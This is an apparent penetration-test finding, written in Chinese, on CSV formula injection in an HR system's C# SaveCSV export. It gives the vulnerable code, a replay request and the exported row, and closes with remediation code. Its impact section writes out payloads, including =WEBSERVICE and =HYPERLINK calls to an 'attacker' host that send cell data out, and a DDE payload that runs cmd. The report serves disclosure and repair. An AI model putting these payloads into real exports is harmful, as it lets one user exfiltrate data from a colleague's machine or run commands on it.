# M-10 CSV 导出公式注入（CSV Injection）

| 项 | 值 |
|---|---|
| **严重性** | Medium (CVSS 3.1 估算 5.5 — `AV:N/AC:L/PR:L/UI:R/S:U/C:H/I:N/A:N`) |
| **漏洞类型** | CWE-1236 CSV 公式注入 |
| **前置条件** | 任意已登录账号可写入含公式前缀的数据；受害者用 Excel 打开导出文件 |
| **影响** | 在打开 CSV 的同事机器上执行公式（数据外带、命令执行、钓鱼） |
| **位置** | `src_HRTL_System/HRTL_System/Data_IN_OUT.cs:120-135`（`SaveCSV`） |
| **PCAP** | `pcap/M10-csv-formula-injection.pcapng`（1.8 KB） |
| **执行日志** | `pcap/M10-csv-formula-injection.log` |
| **重放脚本** | `probe_M10.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`Data_IN_OUT.cs:120-135`：

```csharp
string text3 = (item2.TryGetValue(key, out var value)) ? (value?.ToString() ?? "") : "";
text3 = ((text3 == "1900/1/1 0:00:00") ? "" : text3);
text3 = text3.Replace(",", "，").Replace("\"", "“").Replace("\n", "")
             .Replace("\r", "")
             .Replace("\t", "");
if (Regex.IsMatch(text3, "^(\d{11,})$")) { text3 = "\t" + text3; }   // 只处理长数字
list3.Add("\"" + text3 + "\"");
```

净化只覆盖 `,` `"` `\n` `\r` `\t`，**完全没有处理 `=` `+` `-` `@` 这四种 Excel 公式起始字符**。

对照：代码里已经有"给长数字加 `\t` 前缀"的处理，说明作者意识到 Excel 会把某些内容当公式 —— 但只处理了长数字这一种，遗漏了公式前缀。

## 2. 利用与证据

客户名写成 `=1+1`（或更实际的 `=HYPERLINK(...)`、`=cmd|'/c calc'!A0`）：

```http
POST /AJAX/Data.ashx
Cookie: userToken=csvtok
FormName=Client&Command=Get_List
Data={"PageIndex":1,"PageSize":3000}      # PageSize>2000 走导出分支
→ { "FileName":"Export_20261207202555434.csv" }
```

导出的 CSV 第 2 行：

```
"csvuser","","=1+1","2026-12-07 20:25:55"
```

单元格以 `=` 开头且被双引号包裹 —— **Excel 打开时仍会解析为公式并求值**。

## 3. 危害

- **数据外带**：`=WEBSERVICE("http://attacker/"&A1)`、`=HYPERLINK("http://attacker/?"&B2)` 可把同行数据带出；
- **命令执行**：旧版 Excel 的 `=cmd|'/c calc'!A0` DDE 载荷；
- **钓鱼**：`=HYPERLINK("http://evil","点击查看")` 伪装成正常链接；
- 触发者与受害者分离（员工 A 录入恶意客户名 → 员工 B 导出并用 Excel 打开），隐蔽性强；
- 需要通过 Excel 打开，故定 Medium（依赖用户交互 UI:R）。

## 4. 修复

```csharp
// 在白名单净化里补上公式前缀处理
if (text3.Length > 0 && "=+-@\t\r".Contains(text3[0]))
    text3 = "'" + text3;        // 前置单引号让 Excel 当文本

// 或更彻底：包一层显式文本标记
list3.Add("=\"" + text3.Replace("\"", "\"\"") + "\"");
```

要点：

1. 同时处理 `=` `+` `-` `@` 以及 `\t` `\r` 起始（Excel 也认）；
2. 建议输出 `﻿` BOM + 明确的 `sep=,` 首行，并用 `text/csv` + `Content-Disposition: attachment`；
3. 该净化逻辑应抽成公共函数，供所有导出路径（`SaveCSV` 两个重载 + `Report_csv`）统一调用；
4. 导入侧（`XLS_In`）也应做对称校验，拒绝以公式前缀开头的字段入库。
